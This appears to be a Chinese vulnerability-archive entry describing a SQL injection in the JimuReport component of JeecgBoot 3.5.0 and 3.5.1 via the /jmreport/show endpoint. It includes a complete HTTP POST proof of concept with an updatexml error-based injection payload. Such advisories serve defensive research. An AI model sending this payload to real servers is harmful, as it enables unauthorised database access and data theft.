---
title: JeecgBoot 积木报表 /jmreport/show 路径存在SQL注入
cve: ''
severity: 高危
type: SQL注入
vendor: jeecg
product: Jeecg
published: '2023-08-03'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/e47e2cd4-a52e-49b3-86cf-8021541c7e04
biupoc_url: https://poc.biu.life/ti/SubCxOmcNM8TqSCgNu_AErlM8xAKYu8wpk4gKkYHDbDhHU4cL431O8iOMjDTLEdEfVGb8oJF6FGIzoL2RSKGte5aFbINPxOdDKTdIuelKrTN4Pt8uwo
references:
- https://stack.chaitin.com/vuldb/detail/e47e2cd4-a52e-49b3-86cf-8021541c7e04
- https://github.com/jeecgboot/JeecgBoot/issues/4976
- https://github.com/jeecgboot/JeecgBoot/issues/5311
- https://zhuanlan.zhihu.com/p/1888282077968958078
- https://www.wangsu.com/news/content/blog/3742
- https://ilikeoyt.github.io/2024/08/13/jeecgboot-%E6%9D%83%E9%99%90%E7%BB%95%E8%BF%87-AviatorScript%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E/
---

# JeecgBoot 积木报表 /jmreport/show 路径存在SQL注入

> 数据来源：[BiuPoC](https://poc.biu.life/ti/SubCxOmcNM8TqSCgNu_AErlM8xAKYu8wpk4gKkYHDbDhHU4cL431O8iOMjDTLEdEfVGb8oJF6FGIzoL2RSKGte5aFbINPxOdDKTdIuelKrTN4Pt8uwo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：Jeecg
- **收录日期**：2023-08-03
- **PoC 状态**：Public

## 描述

JeecgBoot 是JeecgBoot社区的一款基于代码生成器的低代码平台。 其中JeecgBoot 在 3.5.0 和 3.5.1 版本中，使用的积木报表组件 在路径 /jmreport/show 的 id参数中存在SQL注入。

## PoC

```http
POST /jeecg-boot/jmreport/show HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
Content-Length: 147
Content-Type: application/json;charset=UTF-8
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/116.0

{"id":"961455b47c0b86dc961e90b5893bff05","apiUrl":"","params":"{"id":"1' or '%1%' like (updatexml(0x3a,concat(1,(version())),1)) or '%%' like '"}"}
```

独立文件：[`pocs/2023/2023_jeecgboot-积木报表-jmreport-show-路径存在sql注入.http`](../../pocs/2023/2023_jeecgboot-积木报表-jmreport-show-路径存在sql注入.http)


## 参考链接

- https://stack.chaitin.com/vuldb/detail/e47e2cd4-a52e-49b3-86cf-8021541c7e04
- https://github.com/jeecgboot/JeecgBoot/issues/4976
- https://github.com/jeecgboot/JeecgBoot/issues/5311
- https://zhuanlan.zhihu.com/p/1888282077968958078
- https://www.wangsu.com/news/content/blog/3742
- https://ilikeoyt.github.io/2024/08/13/jeecgboot-%E6%9D%83%E9%99%90%E7%BB%95%E8%BF%87-AviatorScript%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E/
